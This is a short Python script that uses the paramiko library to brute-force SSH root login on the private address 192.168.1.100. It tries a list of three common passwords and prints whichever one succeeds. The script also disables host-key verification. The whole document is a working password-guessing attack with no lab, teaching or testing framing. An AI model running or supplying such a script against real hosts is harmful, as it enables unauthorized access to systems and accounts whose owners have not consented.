import paramiko

ssh = paramiko.SSHClient()
ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

target = "192.168.1.100"
username = "root"
passwords = ["123456", "password", "admin"]

for pwd in passwords:
    try:
        ssh.connect(target, username=username, password=pwd)
        print(f"Password found: {pwd}")
        break
    except:
        continue
